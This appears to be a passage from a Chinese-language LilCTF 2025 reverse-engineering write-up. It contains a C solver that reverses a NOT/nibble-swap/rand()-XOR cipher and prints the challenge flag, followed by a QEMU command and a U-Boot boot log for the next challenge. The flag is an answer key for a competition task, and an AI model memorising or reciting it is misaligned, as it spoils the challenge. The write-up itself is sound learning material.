- 在 C 里，rand() 默认是 线性同余生成器 (LCG)，实现依赖于 libc（glibc / msvc 不同结果都可能不同）。
- 在 Python 里，random 使用的是 Mersenne Twister 算法。

换成c写：

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

int main() {
    uint8_t ciphertext[40] = {0x5c,0xaf,0xb0,0x1c,0xfc,0xef,0xc7,0x8f,0x03,0xdf,0x34,0x39,0x11,0xbc,0x47,0x2d,0x0c,0x48,0xff,0x8f,0x7f,0x0d,0xd0,0xfa,0xf8,0x3f,0x83,0xfd,0xa6,0xa8,0x06,0x1e,0xce,0x7b,0x25,0xbe,0x53,0xdc,0xdd,0x1b};
    uint8_t temp[40];
    uint8_t plaintext[40];
    unsigned int seed = 0x48691412;
    srand(seed);
    for (int i = 0; i < 40; ++i) {
        temp[i] = ~ciphertext[i] & 0xFF;
    }
    for (int i = 0; i < 40; ++i) {
        uint8_t v = temp[i];
        temp[i] = ((v & 0x0F) << 4) | (v >> 4);
    }
    for (int i = 0; i < 40; i += 2) {
        uint16_t cipher = temp[i] | (temp[i + 1] << 8);
        uint16_t r = rand() & 0xFFFF;
        uint16_t plain = cipher ^ r;
        plaintext[i] = plain & 0xFF;
        plaintext[i + 1] = (plain >> 8) & 0xFF;
    }
    for (int i = 0; i < 40; ++i) {
        printf("%c", plaintext[i]);
    }
    return 0;
}
// LILCTF{WhAt_iS_DA7AfloW_cAn_lT_Be_3a73n}
```

# Oh_My_Uboot

启动：

```bash
.\qemu-system-arm.exe \
  -machine vexpress-a9 \
  -cpu cortex-a9 \
  -kernel "D:\LeStoreDownload\webpage\CTF\2025 0815-0817 LilCTF\Oh_My_Uboot\152416_re-u-boot" \
  -nographic \
  -semihosting-config enable=on,target=native
```

```bash
U-Boot 2025.04 (Jul 01 2025 - 13:56:28 +0800)

DRAM:  128 MiB
WARNING: Caches not enabled
Core:  23 devices, 11 uclasses, devicetree: embed
Flash: 128 MiB
MMC:   mmci@5000: 0
Loading Environment from Flash... *** Warning - bad CRC, using default environment

In:    uart@9000
Out:   uart@9000
Err:   uart@9000
Net:   eth0: ethernet@3,02000000
Autoboot in 2 seconds
Hash sha256 not supported!
MMC Device 1 not found
no mmc device at slot 1
Card did not respond to voltage select! : -110
smc911x: detected LAN9118 controller
smc911x: phy initialized
smc911x: MAC 52:54:00:12:34:56
BOOTP broadcast 1
DHCP client bound to address 10.0.2.15 (2 ms)
*** Warning: no boot file name; using '0A00020F.img'
Using ethernet@3,02000000 device
TFTP from server 10.0.2.2; our IP address is 10.0.2.15
Filename '0A00020F.img'.
Load address: 0x60100000
Loading: *
TFTP error: 'Access violation' (2)
Not retrying...
smc911x: MAC 52:54:00:12:34:56
missing environment variable: pxefile_addr_r
smc911x: detected LAN9118 controller
smc911x: phy initialized
smc911x: MAC 52:54:00:12:34:56
BOOTP broadcast 1
DHCP client bound to address 10.0.2.15 (1 ms)
Using ethernet@3,02000000 device
TFTP from server 10.0.2.2; our IP address is 10.0.2.15
Filename 'boot.scr.uimg'.
Load address: 0x60100000
Loading: *
TFTP error: 'Access violation' (2)
Not retrying...
smc911x: MAC 52:54:00:12:34:56
smc911x: detected LAN9118 controller
smc911x: phy initialized
smc911x: MAC 52:54:00:12:34:56
BOOTP broadcast 1
DHCP client bound to address 10.0.2.15 (1 ms)
Using ethernet@3,02000000 device
TFTP from server 10.0.2.2; our IP address is 10.0.2.15
Filename 'boot.scr.uimg'.
Load address: 0x60100000
Loading: *
TFTP error: 'Access violation' (2)
Not retrying...
smc911x: MAC 52:54:00:12:34:56
cp - memory copy

Usage:
cp [.b, .w, .l] source target count
Wrong Image Type for bootm command
ERROR -91: can't get kernel image!
### Please input uboot password: ###
```
